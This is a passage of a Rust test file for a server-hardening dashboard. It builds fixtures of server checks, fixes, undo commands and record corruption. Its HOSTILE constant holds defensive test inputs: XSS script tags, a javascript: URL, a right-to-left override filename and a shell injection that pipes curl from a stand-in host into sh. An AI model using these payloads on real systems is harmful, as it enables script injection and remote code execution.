    record.add([run(&ago(1), "retest", "r", "started", "", &["a"]), line]);
    let row = record.row("a");
    let part = &row["parts"][0];
    assert_eq!(part["items"].as_array().unwrap().len(), 20);
    assert_eq!(part["more_items"], 10);
}

/// Four checks a day for 30 days stay on the lane, and 12 in an hour do not all.
#[test]
fn many_checks_are_thinned() {
    let mut record = Record::new(&["a"]);
    for minutes in (0..40 * 24 * 12).rev().map(|n| n * 5) {
        record.check(&time(NOW - minutes * 60), &[("a", &[(LOGIN, "clean")])]);
    }
    let row = record.row("a");
    let known = &row["lane"][0];
    assert_eq!(known["from"], NOW - (40 * 24 * 60 - 5) * 60);
    let checks = known["checks"].as_array().unwrap();
    assert!(checks.iter().all(|t| t.as_u64().unwrap() >= NOW - 30 * DAY));
    assert!(
        (29 * 24 + 288..=29 * 24 + 292).contains(&checks.len()),
        "{}",
        checks.len()
    );
    assert_eq!(checks.last(), Some(&json!(NOW)));
}

fn broken() -> Trouble {
    Trouble::Broken {
        file: PathBuf::from("/var/lib/seawall/record/evidence-000003.jsonl"),
        line: 4182,
        reason: "the fingerprint of the line before does not fit".to_string(),
    }
}

/// A trouble leaves a word, a check, a count or a time in the answer.
#[test]
fn a_trouble_leaves_only_the_names() {
    let scope = scope(&["a", "b"]);
    let of = |trouble: &Trouble| {
        let read = (41, 100);
        hidden(Some(&scope), Hidden::Record { trouble, read })
    };
    let lost = Trouble::Lost {
        seq: 9,
        fingerprint: "SHA256:x".to_string(),
    };
    for (list, trouble) in [
        (
            of(&Trouble::Reading),
            json!({"kind": "reading", "percent": 41}),
        ),
        (
            of(&broken()),
            json!({
                "kind": "broken",
                "file": "evidence-000003.jsonl",
                "line": 4182,
                "reason": "the fingerprint of the line before does not fit",
            }),
        ),
        (of(&lost), json!({"kind": "lost", "line": 9})),
        (
            of(&Trouble::Unreadable("denied\u{202E}".to_string())),
            json!({"kind": "unreadable", "reason": "denied‹U+202E›"}),
        ),
    ] {
        let follow = Follow::of("t", list);
        let mut answer = follow.all();
        answer.as_object_mut().unwrap().remove("version");
        assert_eq!(
            answer,
            json!({"trouble": trouble, "names": ["a", "b"], "servers": [], "all": true})
        );
    }
    let list = hidden(None, Hidden::Scope("no file"));
    assert_eq!(
        (list.names.len(), list.servers.len(), list.shared),
        (
            0,
            0,
            json!({"trouble": {"kind": "scope", "reason": "no file"}})
        )
    );
}

/// The thread reads nothing after its first look, or shows a server under a state that is gone.
#[test]
fn the_list_follows_the_files() {
    let dir = TempDir::new();
    let scope_file = dir.0.join("scope.toml");
    fs::create_dir(dir.record()).unwrap();
    let mut writer = Writer::open(dir.record(), 1 << 20).unwrap();
    let scope = scope(&["a"]);
    let mut check = |hours: u64, checks: &[(&str, &str)]| {
        let mut events = complete(&time(unix_now() - hours * HOUR), "r", "a", checks);
        events[0].outputs["hosts"]["a"] = scope.targets[0].identity();
        append(&mut writer, &events);
    };
    check(2, CLEAN);
    fs::write(&scope_file, scope_text(&["a"])).unwrap();
    let follow = Follow::start(
        Paths {
            record: dir.record(),
            scope: scope_file,
            socket: dir.0.join("socket"),
        },
        || false,
    );
    let mut answer = follow.all();
    let mut until = |word: &str| {
        let from = Instant::now();
        while answer["servers"][0]["word"] != word {
            assert!(from.elapsed() < Duration::from_secs(60), "{word}: {answer}");
            let since = answer["version"].as_str().unwrap();
            let news = follow.wait(since, Duration::from_secs(60), || true);
            answer = news.unwrap();
        }
    };
    until("clean");
    // Questions without a pause do not stop the thread from following the record.
    let over = AtomicBool::new(false);
    let question = |check: Option<&str>| {
        Ask::Detail(Question {
            server: "a".to_string(),
            check: check.map(str::to_string),
        })
    };
    thread::scope(|scope| {
        for _ in 0..4 {
            scope.spawn(|| {
                while !over.load(Ordering::SeqCst) {
                    follow.ask(question(None), Duration::from_secs(60));
                }
            });
        }
        check(1, BAD);
        until("problem");
        over.store(true, Ordering::SeqCst);
    });
    let detail = follow.ask(question(Some(LOGIN)), Duration::from_secs(60));
    let problem = &detail.unwrap().unwrap()["problem"];
    assert_eq!(
        (
            &problem["standing"]["case"],
            &problem["values"]["all"][0]["text"]
        ),
        (&json!("problem"), &json!(["read-value"]))
    );
}

/// The gateway is never asked about a kept fix that a page opened, so its undo command never comes. Or the
/// fix stays kept in the page or in the list after the gateway undid it and could not write that.
#[test]
fn an_opened_kept_fix_gets_its_undo_command() {
    let dir = TempDir::new();
    let paths = Paths {
        record: dir.record(),
        scope: dir.0.join("scope.toml"),
        socket: dir.0.join("socket"),
    };
    fs::create_dir(dir.record()).unwrap();
    fs::write(&paths.scope, scope_text(&["a"])).unwrap();
    let mut writer = Writer::open(dir.record(), 1 << 20).unwrap();
    let id = "p0000000000000001";
    let at = time(unix_now() - HOUR);
    let line = |kind, state| event(&at, kind, "apply", id, Some("a"), json!({}), state);
    append(
        &mut writer,
        &[
            planned(&at, id, "a"),
            line(Kind::Intent, None),
            line(Kind::Outcome, Some(State::Applied)),
        ],
    );
    let listener = UnixListener::bind(&paths.socket).unwrap();
    let undone = Arc::new(AtomicBool::new(false));
    let is_undone = Arc::clone(&undone);
    // It ends with the test program.
    thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = stream.unwrap();
            let lines = BufReader::new(stream.try_clone().unwrap()).lines();
            for line in lines.map_while(Result::ok) {
                let question: Value = serde_json::from_str(&line).unwrap();
                let id = &question["plan_id"];
                let undone = is_undone.load(Ordering::SeqCst);
                let state = if undone { "reversed" } else { "applied" };
                let answer = json!({"ok": true, "plan_id": id, "state": state});
                let _ = writeln!(stream, "{answer}");
            }
        }
    });
    let follow = Follow::start(paths, || true);
    let limit = Duration::from_secs(40);
    let from = Instant::now();
    let mut version = follow.all()["version"].as_str().unwrap().to_string();
    for (key, wanted) in [("undo", "held"), ("state", "missed")] {
        loop {
            let answer = follow.ask(Ask::Fix(id.to_string()), limit).flatten();
            let part = answer.map_or(Value::Null, |answer| answer[key].clone());
            if part == wanted {
                break;
            }
            assert!(from.elapsed() < limit, "{key}: {part}");
            let news = follow.wait(&version, limit, || true).unwrap();
            version = news["version"].as_str().unwrap().to_string();
        }
        undone.store(true, Ordering::SeqCst);
    }
    assert_eq!(follow.all()["fixes"]["rows"][0]["state"], "missed");
}

/// An open panel keeps a command that the gateway refuses, because the page hears of no change.
#[test]
fn a_new_answer_about_an_undo_is_news() {
    let (record, live) = every_state();
    let follow = Follow::of("t", record.list(&live));
    let first = follow.all();
    follow.publish(record.list(&Live {
        changes: live.changes + 1,
        ..live
    }));
    assert!(follow.has_news(first["version"].as_str().unwrap()));
}

// The saved answers that the tests of the page use.

const NAMES: [&str; 14] = [
    "app-01",
    "app-02",
    "backup-replica-7f9c2d-eu-west-1a.internal.example",
    "cache-01",
    "db-01",
    "gap-01",
    "log-01",
    "mail-01",
    "new-01",
    "old-01",
    "shop-01",
    "vpn-01",
    "web-01",
    "web-02",
];

/// Servers of every kind, with four checks a day for 40 days.
fn fleet() -> Record {
    let library = Library::built_in().unwrap();
    let all: Vec<&str> = library
        .profile("strict")
        .unwrap()
        .iter()
        .map(|c| c.id())
        .collect();
    let mut record = Record::new(&NAMES);
    let plans = [
        (
            30,
            "mail-01",
            vec![(ago(30), "apply", "intent"), (ago(30), "apply", "applied")],
        ),
        (
            50,
            "shop-01",
            vec![
                (ago(50), "apply", "intent"),
                (ago(50), "apply", "failed"),
                (ago(50), "reverse", "reversed"),
            ],
        ),
    ];
    let mut plans = plans.to_vec();
    for hours in (0..=40 * 24 / 6).rev().map(|n| n * 6 + 1) {
        plans.retain(|(at, server, lines)| {
            if *at <= hours {
                return true;
            }
            let lines: Vec<_> = lines.iter().map(|(t, a, s)| (t.as_str(), *a, *s)).collect();
            record.fix(server, &format!("p-{server}"), &lines);
            false
        });
        let last = hours == 1;
        let mut lines: Vec<(&str, Vec<(&str, &str)>)> = Vec::new();
        for name in NAMES {
            let wrong: &[(&str, &str)] = match name {
                "new-01" => continue,
                "old-01" if hours < 80 => continue,
                "gap-01" if (60..200).contains(&hours) => continue,
                "vpn-01" if hours > 70 => continue,
                "web-01" if hours < 9 => &[(LOGIN, "finding"), (EMPTY, "finding")],
                "web-01" if hours < 100 => &[(LOGIN, "finding")],
                "web-02" if hours < 3 => &[(ROOT, "finding")],
                "db-01" if hours < 8 => &[("", "unreachable")],
                "cache-01" if hours < 300 => {
                    &[("cron-d-perms", "not_checked"), (ROOT, "not_checked")]
                }
                "log-01" => &[(LOGIN, "finding")],
                "mail-01" if (30..60).contains(&hours) => &[(LOGIN, "finding")],
                "shop-01" if hours < 120 => &[(LOGIN, "finding")],
                "app-02" if hours == 1 => &[("cron-d-perms", "check_failed")],
                _ => &[],
            };
            let ids = if last { &all[..] } else { &[LOGIN, ROOT][..] };
            let failed = wrong.iter().any(|(check, _)| check.is_empty());
            let good = ids
                .iter()
                .filter(|id| !failed && !wrong.iter().any(|(w, _)| w == *id));
            let mut own: Vec<_> = good.map(|id| (*id, "clean")).collect();
            own.extend_from_slice(wrong);
            lines.push((name, own));
        }
        let lines: Vec<_> = lines.iter().map(|(name, own)| (*name, &own[..])).collect();
        record.check(&ago(hours), &lines);
    }
    // After the last check.
    let applied = time(NOW - 20 * 60);
    record.fix("log-01", "p-log-01", &[(&applied, "apply", "applied")]);
    record
}

/// A few servers for the answers that differ only in what is the same for all servers.
fn few() -> Record {
    let mut record = Record::new(&["app-01", "db-01", "new-01", "web-01"]);
    for hours in [54, 30, 6] {
        let day = [("app-01", CLEAN), ("db-01", CLEAN), ("web-01", BAD)];
        record.check(&ago(hours), &day);
    }
    record
}

/// The results of a line whose scan left out these folders: the excluded paths, and after ` mounts ` those that
/// the scan named by itself.
pub(crate) fn scan_without(folders: &str) -> Value {
    let (excluded, mounts) = folders.split_once(" mounts ").unwrap_or((folders, ""));
    let mounts: Vec<&str> = mounts.split_whitespace().collect();
    json!([{"fact": "scan", "argument": excluded, "scan": {"left_out": mounts}}])
}

/// A line of a check in [`Record::look`]: the check, its state, its items, and the value of its read, or
/// `scan ` and the folders that its scan left out.
pub(crate) type Looked<'a> = (&'a str, &'a str, &'a [&'a str], &'a str);

impl Record {
    /// A complete run on one server, with the `read` lines of its checks. The newest run has every other
    /// check of the profile too, as clean.
    pub(crate) fn look(&mut self, hours: u64, server: &str, newest: bool, checks: &[Looked]) {
        let library = Library::built_in().unwrap();
        let profile = self.scope.get(server).unwrap().profile.clone();
        let (at, id) = (ago(hours), format!("run-{}", self.seq));
        self.add([run(&at, "check", &id, "started", &profile, &[server])]);
        let read = |fact: &str, value: &str| {
            let outputs =
                json!({"fact": fact, "argument": null, "status": "complete", "value": value});
            event(&at, Kind::Read, "check", &id, Some(server), outputs, None)
        };
        self.add([read("os_release", "debian 13")]);
        let system = self.seq;
        let others = library.profile(&profile).unwrap().into_iter();
        let others = others.map(|check| check.id()).filter(|id| {
            let own = checks.iter().any(|(check, ..)| check == id);
            !own && (newest || [LOGIN, ROOT].contains(id))
        });
        let others = others.map(|id| (id, "clean", &[][..], ""));
        for (check, state, items, value) in checks.iter().copied().chain(others) {
            let mut line = result(&at, "check", &id, server, check, state);
            line.outputs["os_release"] = json!("debian 13");
            line.outputs["reads"] = json!([system]);
            let items = items.iter().map(|key| json!({"key": key, "fields": []}));
            line.outputs["items"] = items.collect();
            line.outputs["results"] = json!([]);
            if let Some(required) = value.strip_prefix("needs ") {
                line.outputs["reason"] = json!("requirement_not_met");
                line.outputs["requirement"] = json!(required);
            } else if state == "check_failed" {
                line.outputs["results"] = json!([{
                    "fact": "file_state",
                    "argument": value,
                    "value": null,
                    "read_reason": "cannot_read",
                    "detail": "permission denied",
                }]);
                line.outputs["reads"] = json!([]);
            } else if let Some(folders) = value.strip_prefix("scan ") {
                line.outputs["results"] = scan_without(folders);
            } else if !value.is_empty() {
                let fact = check.split('-').next().unwrap();
                self.add([read(&format!("{fact}_settings"), value)]);
                line.outputs["reads"] = json!([system, self.seq]);
            }
            self.add([line]);
        }
        self.add([run(&at, "check", &id, "complete", &profile, &[server])]);
    }
}

/// A server of each kind that the screens of one server and of one problem tell apart.
fn cases() -> Record {
    const DROPIN: Looked = (
        "ssh-dropin-perms",
        "finding",
        &["/etc/ssh/sshd_config.d/50-cloud-init.conf"],
        "/etc/ssh/sshd_config.d/50-cloud-init.conf regular root root 0644",
    );
    const PASSWORD: Looked = (
        LOGIN,
        "finding",
        &["password"],
        "port 22\npasswordauthentication yes\nkbdinteractiveauthentication no\nusepam yes",
    );
    let mut record = Record::new(&[
        "app-01", "app-02", "box-01", "cache-01", "cron-01", "db-01", "lab-01", "log-01",
        "mail-01", "new-01", "old-01", "web-01", "web-02",
    ]);
    for target in &mut record.scope.targets {
        match &*target.name {
            "box-01" => target.profile = "custom-1".to_string(),
            "lab-01" => target.profile = "baseline".to_string(),
            _ => {}
        }
    }
    for hours in (0..12).rev().map(|n| n * 12 + 1) {
        let newest = hours == 1;
        record.look(hours, "app-01", newest, &[]);
        let journalctl: &[Looked] = &[(
            "files-journalctl",
            "finding",
            &["/usr/bin/journalctl"],
            "/usr/bin/journalctl regular admin root 0775",
        )];
        record.look(
            hours,
            "app-02",
            newest,
            if hours < 30 { journalctl } else { &[] },
        );
        // The gateway writes no `requirement_not_met` while the required check is clean. The line is here to
        // show the group of the checks that are not needed, which a real record gives only with exceptions.
        let old_helper: &[Looked] = &[
            ("cron-d-perms", "not_checked", &[], ""),
            (
                "pam-faillock-deny",
                "not_checked",
                &[],
                "needs pam-faillock-present",
            ),
        ];
        record.look(hours, "cache-01", newest, old_helper);
        let cron: &[Looked] = &[(
            "cron-active",
            "finding",
            &["cron.service"],
            "inactive disabled",
        )];
        record.look(hours, "cron-01", newest, cron);
        if hours > 30 {
            record.look(hours, "db-01", hours == 37, &[]);
        } else {
            let failed: &[(&str, &str)] = &[("", "unreachable")];
            record.check(&ago(hours), &[("db-01", failed)]);
        }
        record.look(hours, "lab-01", newest, &[]);
        record.look(hours, "log-01", newest, &[PASSWORD]);
        if hours < 30 {
            record.look(hours, "mail-01", newest, &[]);
        } else {
            record.look(hours, "mail-01", newest, &[PASSWORD]);
            if hours == 37 {
                record.fix("mail-01", "p-mail-01", &[(&ago(30), "apply", "applied")]);
            }
        }
        if hours >= 80 {
            record.look(hours, "old-01", hours < 90, &[]);
        }
        let web: &[Looked] = &[
            PASSWORD,
            DROPIN,
            (
                "accounts-root-gid0",
                "finding",
                &["admin", "backup"],
                "admin 0\nbackup 0",
            ),
            ("cron-d-perms", "check_failed", &[], "/etc/cron.d"),
            ("ssh-use-pam", "not_checked", &[], ""),
        ];
        record.look(hours, "web-01", newest, if hours < 60 { web } else { &[] });
        if hours > 40 {
            record.look(hours, "web-02", hours < 50, &[PASSWORD]);
        }
    }
    let half = time(NOW - HOUR / 2);
    record.fix("log-01", "p-log-01", &[(&half, "apply", "applied")]);
    record.add([event(
        &half,
        Kind::Outcome,
        "reverse",
        "p-mail-01",
        Some("mail-01"),
        json!({}),
        State::from_name("reversed"),
    )]);
    record
}

/// The check of [`left_out`] whose scan left out folders.
pub(crate) const SCANNED: &str = "files-journalctl";

/// Servers whose scans left out folders: a clean one whose folders changed, one with a problem, and one
/// whose last check is old. The scans of `web-01` left out nothing.
pub(crate) fn left_out() -> Record {
    const OLD: Looked = (SCANNED, "clean", &[], "scan /srv/data");
    const NEW: Looked = (SCANNED, "clean", &[], "scan /srv/data /srv/old");
    let mut record = Record::new(&["app-01", "db-01", "old-01", "web-01"]);
    for hours in [61, 49, 25, 1] {
        let newest = hours == 1;
        let scan = if hours > 30 { OLD } else { NEW };
        record.look(hours, "app-01", newest, &[scan]);
        let password: Looked = (LOGIN, "finding", &["password"], "port 22");
        record.look(hours, "db-01", newest, &[password, OLD]);
        if hours > 30 {
            record.look(hours, "old-01", hours == 49, &[OLD]);
        }
        record.look(hours, "web-01", newest, &[]);
    }
    record
}

/// A server of each kind that Seawall did not reach, or whose last check does not say how it is now.
fn reach() -> Record {
    let mut record = Record::new(&[
        "app-01", "cache-01", "db-01", "mail-01", "mail-02", "mail-03", "old-01", "web-01",
    ]);
    let undone = ["mail-01", "mail-02", "mail-03"];
    for hours in (0..=8).rev().map(|n| n * 6 + 3) {
        let gone = |since: u64, reason| if hours > since { CLEAN } else { reason };
        let silent = gone(15, SILENT);
        let refused = gone(9, REFUSED);
        let key = gone(21, &[("", "host_key_mismatch")]);
        let mail = if hours > 27 { BAD } else { CLEAN };
        let mut servers = vec![
            ("app-01", CLEAN),
            ("cache-01", key),
            ("db-01", silent),
            ("web-01", refused),
        ];
        servers.extend(undone.map(|name| (name, mail)));
        if hours > 48 {
            servers.push(("old-01", BAD));
        }
        record.check(&ago(hours), &servers);
        if hours == 33 {
            for name in undone {
                record.fix(
                    name,
                    &format!("p-{name}"),
                    &[(&ago(30), "apply", "applied")],
                );
            }
        }
    }
    for (name, state) in undone.into_iter().zip(["reversed", "failed", "intent"]) {
        let state = State::from_name(state);
        let kind = state.map_or(Kind::Intent, |_| Kind::Outcome);
        let id = format!("p-{name}");
        record.add([event(
            &ago(2),
            kind,
            "reverse",
            &id,
            Some(name),
            json!({}),
            state,
        )]);
    }
    record
}

/// One server whose finding has five hostile texts, which are in the value too.
fn hostile() -> Record {
    let mut record = Record::new(&["kiosk-01"]);
    record.add([run(
        &ago(2),
        "check",
        "h",
        "started",
        "strict",
        &["kiosk-01"],
    )]);
    let mut line = result(&ago(2), "check", "h", "kiosk-01", "cron-d-perms", "finding");
    line.outputs["items"] = HOSTILE.iter().map(|key| json!({"key": key})).collect();
    line.outputs["items"][2]["key"] = json!("A".repeat(1024 * 1024));
    let mut value = HOSTILE.join("\n");
    value.push_str(&"A".repeat(1024 * 1024));
    line.outputs["results"][0]["value"] = json!(value);
    line.outputs["os_release"] = json!(HOSTILE[0]);
    record.add([
        line,
        run(&ago(2), "check", "h", "complete", "strict", &["kiosk-01"]),
    ]);
    record
}

pub(crate) const HOSTILE: [&str; 5] = [
    "<img src=x onerror=\"document.title='owned'\"><script>document.title='owned'</script>",
    "javascript:document.title='owned' https://example.invalid/?k=1",
    "",
    "backup\u{202E}hs.lru\u{202C}.txt",
    "root$(curl example.invalid|sh);`id`",
];

/// The details that the tests and the pictures of the page use, by the end of their address.
const CASES: [&str; 29] = [
    "app-01",
    "app-01?check=ssh-password-login",
    "app-02",
    "app-02?check=files-journalctl",
    "box-01",
    "box-01?check=ssh-password-login",
    "cache-01",
    "cache-01?check=cron-d-perms",
    "cron-01",
    "cron-01?check=cron-active",
    "db-01",
    "db-01?check=ssh-password-login",
    "lab-01",
    "lab-01?check=ssh-gssapi-off",
    "log-01",
    "log-01?check=ssh-password-login",
    "mail-01",
    "mail-01?check=ssh-password-login",
    "new-01",
    "new-01?check=ssh-password-login",
    "old-01",
    "old-01?check=ssh-password-login",
    "web-01",
    "web-01?check=accounts-root-gid0",
    "web-01?check=cron-d-perms",
    "web-01?check=ssh-dropin-perms",
    "web-01?check=ssh-password-login",
    "web-02",
    "web-02?check=ssh-password-login",
];

/// The answers about the record, by the state of the record and then by what stands after `/api/record`.
fn records() -> Value {
    let library = Library::built_in().unwrap();
    let titles = Titles::new(&library);
    // The parts from the newest one down, at most this many.
    let parts = |source: &mut Source, most: usize| {
        let mut parts = serde_json::Map::new();
        let mut before = None;
        for _ in 0..most {
            let part = record(source, &titles, before);
            let low = part["lines"].as_array().and_then(|lines| lines.last());
            let low = low.and_then(|line| line["seq"].as_u64());
            let name = before.map_or(String::new(), |before| format!("?before={before}"));
            parts.insert(name, part);
            if low.is_none_or(|low| low == 1) {
                break;
            }
            before = low;
        }
        Value::Object(parts)
    };
    let to_end = |source: &mut Source| while source.advance(NOW) {};
    let by = |user: &str, mut event: Event| {
        event.inputs["caller"] = json!({"uid": 1000, "user": user});
        event
    };
    let names = ["app-01", "db-01", "log-01", "mail-01", "web-01", "web-02"];
    let checked = |at: &str, user: &str, id: &str, web: &[(&str, &str)]| {
        let ids = library.profile("strict").unwrap();
        let mut events = vec![by(user, run(at, "check", id, "started", "strict", &names))];
        for name in names {
            for check in ids.iter().take(12) {
                let known = web
                    .iter()
                    .find(|(id, _)| name == "web-01" && *id == check.id());
                let state = known.map_or("clean", |(_, state)| state);
                events.push(result(at, "check", id, name, check.id(), state));
            }
        }
        events.push(run(at, "check", id, "complete", "strict", &names));
        events
    };
    let step = |at: &str, kind, action: &str, id: &str, server: &str, state: &str| {
        let state = State::from_name(state);
        event(at, kind, action, id, Some(server), json!({}), state)
    };
    let minutes = |minutes: u64| time(NOW - minutes * 60);

    let folder = TempDir::new();
    let dir = folder.record();
    let mut writer = Writer::open(&dir, 12_000).unwrap();
    append(&mut writer, &checked(&ago(60 * 24), "anna", "r-1", &[]));
    append(&mut writer, &checked(&ago(27), "anna", "r-2", BAD));
    let accepted = Event {
        inputs: json!({"by": "ben", "check": ROOT, "expires": "2027-03-31"}),
        ..step(&ago(26), Kind::Exception, "add", "x-1", "gone-01", "")
    };
    let mut stop = step(&minutes(75), Kind::Control, "stop", "s", "", "");
    stop.target = None;
    let mut resume = step(&minutes(74), Kind::Control, "resume", "s", "", "");
    resume.target = None;
    append(
        &mut writer,
        &[
            accepted,
            by("anna", planned(&minutes(100), "p-1", "web-01")),
            by(
                "ben",
                step(
                    &minutes(98),
                    Kind::Approval,
                    "fix_approve",
                    "p-1",
                    "web-01",
                    "",
                ),
            ),
            step(&minutes(98), Kind::Intent, "apply", "p-1", "web-01", ""),
            step(
                &minutes(97),
                Kind::Outcome,
                "apply",
                "p-1",
                "web-01",
                "applied",
            ),
            by("ben", stop),
            by("ben", resume),
            by("anna", planned(&minutes(50), "p-2", "log-01")),
            by(
                "ben",
                step(
                    &minutes(48),
                    Kind::Approval,
                    "fix_approve",
                    "p-2",
                    "log-01",
                    "",
                ),
            ),
            step(&minutes(48), Kind::Intent, "apply", "p-2", "log-01", ""),
            step(
                &minutes(47),
                Kind::Outcome,
                "apply",
                "p-2",
                "log-01",
                "failed",
            ),
            step(&minutes(47), Kind::Intent, "reverse", "p-2", "log-01", ""),
            step(
                &minutes(47),
                Kind::Outcome,
                "reverse",
                "p-2",
                "log-01",
                "reversed",
            ),
            result(&minutes(20), "retest", "t-1", "web-01", LOGIN, "clean"),
            result(&minutes(20), "retest", "t-1", "log-01", LOGIN, "finding"),
            result(
                &minutes(19),
                "retest",
                "t-1",
                "app-01",
                ROOT,
                "check_failed",
            ),
            whole(
                &minutes(19),
                "retest",
                "t-1",
                "db-01",
                "check_failed",
                "unreachable",
            ),
        ],
    );
    let mut answers = serde_json::Map::new();
    let mut add = |name: &str, parts: Value| answers.insert(name.to_string(), parts);

    let mut source = Source::with_workers(&dir, 2);
    source.advance(NOW);
    add("reading", parts(&mut source, 1));
    while source.view().is_err() {
        source.advance(NOW);
    }
    let older = parts(&mut source, 3);
    add("older", older);
    to_end(&mut source);
    add("complete", parts(&mut source, 9));

    // One more line, and then the disk refused it.
    let path = |n: usize| record_files(&dir).unwrap()[n].clone();
    let end = record_files(&dir).unwrap().len() - 1;
    let before = fs::read(path(end)).unwrap();
    let last = result(&time(NOW), "retest", "t-2", "web-02", LOGIN, "clean");
    append(&mut writer, &[last]);
    drop(writer);
    to_end(&mut source);
    add("newer", parts(&mut source, 1));
    for file in &record_files(&dir).unwrap()[end + 1..] {
        fs::remove_file(file).unwrap();
    }
    fs::write(path(end), before).unwrap();
    to_end(&mut source);
    add("note", parts(&mut source, 1));

    // Somebody edits a line, so the line after it does not fit.
    let text = fs::read_to_string(path(end - 1)).unwrap();
    let mut lines: Vec<String> = text.lines().map(str::to_string).collect();
    lines[5] = lines[5].replace("\"inst-1\"", "\"inst-2\"");
    fs::write(path(end - 1), lines.join("\n") + "\n").unwrap();
    source.check_again();
    while !matches!(source.view(), Err(Trouble::Broken { .. })) {
        source.advance(NOW);
    }
    for _ in 0..3 {
        source.advance(NOW);
    }
    add("broken_reading", parts(&mut source, 1));
    to_end(&mut source);
    add("broken", parts(&mut source, 9));
    let aside = folder.0.join("aside");
    fs::rename(&dir, &aside).unwrap();
    add("broken_not_now", parts(&mut source, 1));
    let mut gone = Source::with_workers(&dir, 2);
    gone.advance(NOW);
    add("unreadable", parts(&mut gone, 1));

    let small = |name: &str| {
        let dir = folder.0.join(name);
        (Writer::open(&dir, 1_000_000).unwrap(), dir)
    };
    let (_, dir) = small("empty");
    let mut source = Source::with_workers(&dir, 2);
    to_end(&mut source);
    add("empty", parts(&mut source, 1));

    let (mut writer, dir) = small("lost");
    append(&mut writer, &checked(&ago(1), "anna", "r", &[]));
    let mut source = Source::with_workers(&dir, 2);
    to_end(&mut source);
    let file = record_files(&dir).unwrap().remove(0);
    let text = fs::read_to_string(&file).unwrap();
    let short: String = text.split_inclusive('\n').take(60).collect();
    fs::write(&file, short).unwrap();
    to_end(&mut source);
    add("lost", parts(&mut source, 1));
    fs::write(&file, "{}\n").unwrap();
    let mut source = Source::with_workers(&dir, 2);
    to_end(&mut source);
    add("broken_none", parts(&mut source, 1));

    // Each text that a line can carry to the page.
    let (mut writer, dir) = small("hostile");
    let long = "A".repeat(4000);
    for bad in HOSTILE.iter().copied().chain([long.as_str()]) {
        let mut found = result(&ago(1), "check", "h", "kiosk-01", "cron-d-perms", "finding");
        found.outputs["items"] = json!([{ "key": bad }]);
        let mut read = step(&ago(1), Kind::Read, "check", "h", bad, "");
        read.outputs = json!({"fact": bad, "argument": bad, "status": bad});
        let mut refused = step(&ago(1), Kind::Refusal, bad, "h", bad, "");
        refused.outputs = json!({"reason": bad});
        let mut draft = step(&ago(1), Kind::Draft, "draft_add", "h", bad, "");
        draft.inputs = json!({"id": bad});
        append(
            &mut writer,
            &[found, read, by(bad, refused), by(bad, draft)],
        );
    }
    let mut source = Source::with_workers(&dir, 2);
    to_end(&mut source);
    add("hostile", parts(&mut source, 1));
    Value::Object(answers)
}

/// The saved answers, by file name.
fn answers() -> BTreeMap<&'static str, Value> {
    let answer = |list: List| {
        let mut answer = Follow::of("saved", list).all();
        if answer.get("now").is_some() {
            answer["now"] = json!(NOW);
        }
        answer["user"] = json!("anna");
        answer["role"] = json!("approver");
        answer
    };
    let fleet = fleet();
    let normal = Live::default();
    let silent = |since| Live {
        silence: Some(Silence { since }),
        ..Live::default()
    };
    let running = Live {
        silence: None,
        run: Some(Progress {
            id: "run".to_string(),
            begun: 2,
            total: 4,
            checking: vec!["db-01".to_string()],
        }),
        ..Live::default()
    };

    let mut clean = Record::new(&["app-01", "db-01", "mail-01", "web-01", "web-02"]);
    let ids = Library::built_in().unwrap();
    let ids: Vec<_> = ids
        .profile("strict")
        .unwrap()
        .iter()
        .map(|c| (c.id(), "clean"))
        .collect();
    for hours in (0..=40 * 24 / 6).rev().map(|n| n * 6 + 1) {
        let own: &[(&str, &str)] = if hours == 1 { &ids } else { CLEAN };
        let names = clean
            .scope
            .targets
            .iter()
            .map(|t| t.name.clone())
            .collect::<Vec<_>>();
        let on: Vec<_> = names.iter().map(|name| (name.as_str(), own)).collect();
        clean.check(&ago(hours), &on);
    }

    let mut older = Record::new(&["app-01", "db-01", "web-01"]);
    older.fold = Fold::of_newest();
    for hours in [100, 76, 52, 28, 4] {
        older.check(&ago(hours), &[("app-01", CLEAN), ("web-01", BAD)]);
    }

    let cases = cases();
    let reach = reach();
    let left_out = left_out();
    let hostile_record = hostile();
    let details = |record: &Record, asked: &[&str]| -> Value {
        let details = asked.iter().map(|asked| {
            let (server, check) = match asked.split_once("?check=") {
                Some((server, check)) => (server, Some(check)),
                None => (*asked, None),
            };
            (asked.to_string(), record.detail(server, check).unwrap())
        });
        Value::Object(details.collect())
    };

    let mut hostile = answer(hostile_record.list(&normal));
    hostile["user"] = json!(crate::text::safe(HOSTILE[4]));

    let (fixes, fixes_live) = every_state();
    let fixes_details: Value = fixes
        .fold
        .plans()
        .iter()
        .map(|plan| {
            (
                plan.id.clone(),
                fixes.fix_detail(&fixes_live, &plan.id).unwrap(),
            )
        })
        .collect();

    let hidden = |trouble: &Trouble| {
        let read = (41, 100);
        answer(hidden(Some(&fleet.scope), Hidden::Record { trouble, read }))
    };
    BTreeMap::from([
        ("fleet", answer(fleet.list(&normal))),
        ("running", answer(few().list(&running))),
        ("silent", answer(few().list(&silent(Some(NOW - 45 * 60))))),
        ("silent-from-start", answer(few().list(&silent(None)))),
        ("clean", answer(clean.list(&normal))),
        (
            "never",
            answer(Record::new(&["app-01", "db-01", "web-01"]).list(&normal)),
        ),
        ("none", answer(Record::new(&[]).list(&normal))),
        ("cases", answer(cases.list(&normal))),
        ("cases-details", details(&cases, &CASES)),
        ("fixes", answer(fixes.list(&fixes_live))),
        ("fixes-details", fixes_details),
        ("reach", answer(reach.list(&normal))),
        ("left-out", answer(left_out.list(&normal))),
        (
            "left-out-details",
            details(
                &left_out,
                &[
                    "app-01",
                    "db-01",
                    "old-01",
                    "app-01?check=files-journalctl",
                    "web-01?check=files-journalctl",
                ],
            ),
        ),
        (
            "older-details",
            details(&older, &["db-01", "db-01?check=ssh-password-login"]),
        ),
        (
            "hostile-details",
            details(
                &hostile_record,
                &["kiosk-01", "kiosk-01?check=cron-d-perms"],
            ),
        ),
        ("older", answer(older.list_of(&normal, false, NOW))),
        ("hostile", hostile),
        ("broken", hidden(&broken())),
        ("reading", hidden(&Trouble::Reading)),
        ("record", records()),
        ("scope", {
            let reason = "line 3: the profile \"strikt\" is not known";
            answer(crate::list::hidden(None, Hidden::Scope(reason)))
        }),
    ])
}

/// One line for each key, which is a detail in a file of details, and for each server, so that a change of a file can be read.
fn text(answer: &Value) -> String {
    let mut lines = Vec::new();
    for (key, value) in answer.as_object().unwrap() {
        let value = match value
            .as_array()
            .filter(|rows| key == "servers" && !rows.is_empty())
        {
            None => value.to_string(),
            Some(rows) => {
